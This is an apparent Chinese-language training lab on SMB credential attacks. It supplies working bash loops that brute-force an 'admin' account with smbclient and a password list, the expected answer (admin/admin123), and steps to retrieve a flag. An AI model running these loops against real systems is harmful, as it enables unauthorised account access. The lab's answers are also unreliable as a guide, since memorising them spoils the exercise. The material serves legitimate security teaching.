# 练习 3.2：多凭据测试

## 开始之前

在练习 3.1 中，你测试了单个用户名-口令对。之所以奏效，是因为那个口令很明显。在实践中，你很少第一次就猜中正确的口令。本次练习教你用 bash 循环来编写多口令测试脚本；这项技能适用于任何协议，而不只是 SMB。

你的 VPN 必须已连接，终端已打开。在继续之前，你应当已经熟悉练习 3.1 中的 `smbclient` 语法。

## 场景

练习 3.1 中的手动测试奏效了，但当你有一份常见口令列表要尝试时，一次只测一个口令并不实际。FinanceCorp 的 IT 总监 James Mitchell 想让你演示一种更快的方法。目标上有一个名为 “private” 的 SMB 共享需要认证。你的任务是通过针对已知用户名 `admin` 测试一份常见口令列表，找出有效凭据。

## 你的目标

- 使用 bash 循环针对 SMB 服务测试多个口令
- 编写使凭据测试自动化的 bash 脚本
- 从多次尝试的输出中识别有效凭据
- 使用发现的凭据认证并获取 Flag

---

## 背景：扩大规模：从一次测试到多次测试

在练习 3.1 中，你测试了一个用户名和一个口令。对单次猜测来说这没问题，但真实项目需要测试几十个或几百个候选。凭据攻击有三种截然不同的策略，理解它们之间的差异很重要：

**暴力破解**：针对单个用户账户测试许多口令。暴力破解是最直接的方法，但风险最高。如果目标有账户锁定策略，你的目标账户在几次失败后就会被锁定。

**口令喷洒**：用一个口令测试许多用户账户。喷洒更安全，因为你把尝试分散到多个账户上。如果锁定阈值是每个账户 5 次失败，你可以在每个账户上测试 4 个口令而不触发锁定。口令喷洒是大多数真实项目中的首选技术。

**撞库**：测试来自泄露数据库的用户名:口令对。如果用户在之前的数据泄露中复用了口令，这就能找出来。你不是在猜测；你是在重放来自其他站点的已知凭据。

账户锁定策略是对抗暴力破解攻击的主要防御。许多系统在 N 次失败尝试后（通常是 3 到 5 次）将账户锁定一段设定的时间。口令喷洒通过每个账户从不测试超过几个口令来避开这一点。在运行任何凭据攻击之前，始终要考虑锁定策略。

对于本次练习，你执行的是纵向暴力破解：针对一个已知用户（`admin`）测试许多口令。实验环境不强制账户锁定，所以你可以自由测试。

## 工具入门：用于凭据测试的 Bash `for` 循环

Bash `for` 循环让你用不同的值重复执行命令；在这里就是不同的口令。你在练习 3.1 中已经了解 `smbclient` 语法。现在你把它包进一个循环。

**基本语法：**

!!! kali "针对 IPC$ 循环遍历口令"
    这个循环遍历一份硬编码的口令列表，回显每次尝试，并把它送入 smbclient。

    ```bash
    for pass in password admin admin123 password123 123456; do
      echo "Testing: admin / $pass"
      smbclient //<target_ip>/IPC$ -U "admin%$pass" -c 'exit' 2>&1
    done
    ```

    留意任何不返回 `NT_STATUS_LOGON_FAILURE` 的尝试；那就是你的有效口令。

每个组成部分的作用如下：

- `for pass in ...`：循环遍历 `in` 之后的每个词，把当前词存入变量 `pass`
- `smbclient //<target_ip>/IPC$`：尝试与 IPC$ 共享建立 SMB 连接，每台 Windows 机器都暴露该共享。你使用 IPC$ 来测试凭据，而无需知道具体的共享名
- `-U "admin%$pass"`：以 `user%password` 格式传递用户名和口令。`$pass` 变量会被替换为循环中的当前口令
- `-c 'exit'`：告诉 smbclient 在认证后立即断开。你只关心登录是否成功，而不关心浏览文件
- `2>&1`：把 stderr 重定向到 stdout，以便捕获所有输出，包括像 `NT_STATUS_LOGON_FAILURE` 这样的错误消息

**带成功检测的改进版本：**

!!! kali "带自动成功检测的循环"
    加入 `grep` 检查，可以把原始输出变成每个口令清晰的通过或失败判定。

    ```bash
    for pass in password admin admin123 password123 123456; do
      result=$(smbclient //<target_ip>/IPC$ -U "admin%$pass" -c 'exit' 2>&1)
      if echo "$result" | grep -q "NT_STATUS_LOGON_FAILURE"; then
        echo "[-] Failed: admin / $pass"
      else
        echo "[+] SUCCESS: admin / $pass"
      fi
    done
    ```

    改进后的循环版本把 smbclient 的输出捕获到变量中，并检查其中是否包含 `NT_STATUS_LOGON_FAILURE` 字符串。如果该字符串存在，登录失败。如果不存在，登录成功。`grep -q` 标志会抑制输出；grep 只设置退出码，而 `if` 语句检查它。

**从文件读取口令：**

!!! kali "从文件读取口令"
    对于更大的列表，用文件驱动循环，而不是内联词表。

    ```bash
    while read pass; do
      smbclient //<target_ip>/IPC$ -U "admin%$pass" -c 'exit' 2>&1 | \
        grep -q "NT_STATUS_LOGON_FAILURE" || echo "[+] Valid: admin/$pass"
    done < passwords.txt
    ```

    读取文件的版本使用 `while read` 逐行处理文件。`||` 运算符是一种简写，意思是 “如果前一条命令失败（grep 没有找到失败字符串），就运行下一条命令”。用直白的话说：如果没有登录失败，就把这对凭据打印为有效。

---

## 操作步骤

### 第 1 步：启动练习

在浏览器中打开平台并启动练习环境。

- 导航到 **练习** 并找到 “多凭据测试” 实验
- 点击**启动**，等待状态变为**运行中**
- 记下活动实验视图中显示的**目标 IP**

### 第 2 步：创建口令列表

!!! kali "创建口令列表"
    与其把口令直接输入到循环里，不如创建一个包含常见口令的文件。在你的终端中运行以下命令：

    ```bash
    cat > passwords.txt << 'EOF'
    password
    admin
    admin123
    password123
    123456
    letmein
    welcome
    qwerty
    EOF
    ```

    heredoc 会创建一个名为 `passwords.txt` 的文件，其中有八个常见口令，每行一个。在真实项目中，你的口令列表会大得多，但八个条目足以演示这项技术。

### 第 3 步：运行凭据测试循环

!!! kali "运行凭据测试循环"
    现在运行带成功检测的改进版循环。把 `<target_ip>` 替换为活动实验视图中的 IP：

    ```bash
    for pass in $(cat passwords.txt); do
      result=$(smbclient //<target_ip>/IPC$ -U "admin%$pass" -c 'exit' 2>&1)
      if echo "$result" | grep -q "NT_STATUS_LOGON_FAILURE"; then
        echo "[-] Failed: admin / $pass"
      else
        echo "[+] SUCCESS: admin / $pass"
      fi
    done
    ```

    大多数行会报告失败；有一行会报告有效口令的成功。

### 第 4 步：查看输出

循环运行时观察终端。大多数行显示 `[-] Failed`，表示口令无效。有一行显示 `[+] SUCCESS`，对应口令 `admin123`。你的输出应当与下面类似：

```
[-] Failed: admin / password
[-] Failed: admin / admin
[+] SUCCESS: admin / admin123
[-] Failed: admin / password123
[-] Failed: admin / 123456
[-] Failed: admin / letmein
[-] Failed: admin / welcome
[-] Failed: admin / qwerty
```

有效凭据是 `admin` / `admin123`。

### 第 5 步：认证到 private 共享

!!! kali "使用发现的凭据进行认证"
    使用发现的凭据连接到 “private” 共享：

    ```bash
    smbclient //<target_ip>/private -U admin%admin123
    ```

    你应该会看到 `smb: \>` 提示符，确认认证成功。

### 第 6 步：下载 Flag

!!! kali "列出并下载 Flag 文件"
    列出共享的内容并下载 Flag 文件：

    ```
    smb: \> ls
    smb: \> get flag.txt
    smb: \> exit
    ```

    `flag.txt` 文件会落到你在 Kali 上的当前工作目录中。

### 第 7 步：读取 Flag

!!! kali "读取下载的 Flag"
    回到终端，读取下载的文件：

    ```bash
    cat flag.txt
    ```

    Flag 的格式为 `OCR{<flag_here>}`。

    把它粘贴到平台上的**提交 Flag**表单中并点击**提交**。

---

### 记录你的发现

> **使用的口令列表：**
>
> ```
> (paste the contents of your passwords.txt here)
> ```
>
> **测试结果：**
>
> | 测试的口令 | 结果（成功/失败） |
> |-----------------|--------------------------|
> |                 |                          |
> |                 |                          |
> |                 |                          |
> |                 |                          |
> |                 |                          |
> |                 |                          |
> |                 |                          |
> |                 |                          |
>
> **发现的凭据：** ___________________________
>
> **如何提交：**在练习页面上按你恢复 Flag 时的原样输入，保留 `OCR{...}` 外层包裹。
>
> **Flag：** ___________________________

---

## 分析问题

花点时间思考这些问题。它们会强化你在后续练习中需要的概念。

**1. 你针对一个用户测试了 8 个口令。如果 FinanceCorp 有 5 次失败尝试的账户锁定策略，会发生什么？**

??? note "显示答案"

    账户会在第 5 次失败尝试后被锁定。你的循环会继续测试剩余的口令，但锁定后的每次尝试都会失败，无论口令是否正确。你需要等待锁定计时器到期，或者完全换一种方法。锁定风险正是真实项目中首选口令喷洒（一个口令跨多个用户）的原因。

**2. 你的 bash 循环按顺序测试口令。你怎样才能让测试更快？**

??? note "显示答案"

    你可以使用后台进程（`&`）或像 `xargs -P` 这样的工具并行运行多个 smbclient 连接。然而，更快的测试会产生更多网络噪声，并增加触发账户锁定或入侵检测系统的风险。像 CrackMapExec（练习 3.3）这样的专用工具会自动处理并行，并提供比手写 bash 更清晰的输出。

**3. 你创建了一份包含 8 个条目的自定义口令列表。在一次真实项目中，你会在哪里找到更大、更完整的字典？**

??? note "显示答案"

    Kali Linux 在 `/usr/share/wordlists/` 中提供了字典：最著名的是 `rockyou.txt`，其中包含来自一次真实数据泄露的大约 1,400 万个口令。SecLists（可在 GitHub 上获取）提供了按类型、长度和上下文分类整理的口令列表。你还可以根据目标组织的名称、年份和常见模式创建自定义列表（例如 `FinanceCorp2024`、`Finance2024#`）。

---

## 关键要点

- Bash `for` 循环可跨任何协议自动化重复的凭据测试
- 成功检测通过检查 smbclient 输出中是否缺少 `NT_STATUS_LOGON_FAILURE` 来实现
- 自定义口令列表应包含默认口令、键盘模式和公司特定的猜测
- 账户锁定策略是对抗暴力破解的主要防御；测试前务必考虑它们
- Bash 循环可行，但速度慢且脆弱。下一个练习引入 CrackMapExec；一个专用工具，能更快地完成 SMB 暴力破解，输出更好，并原生支持 SMBv2/v3
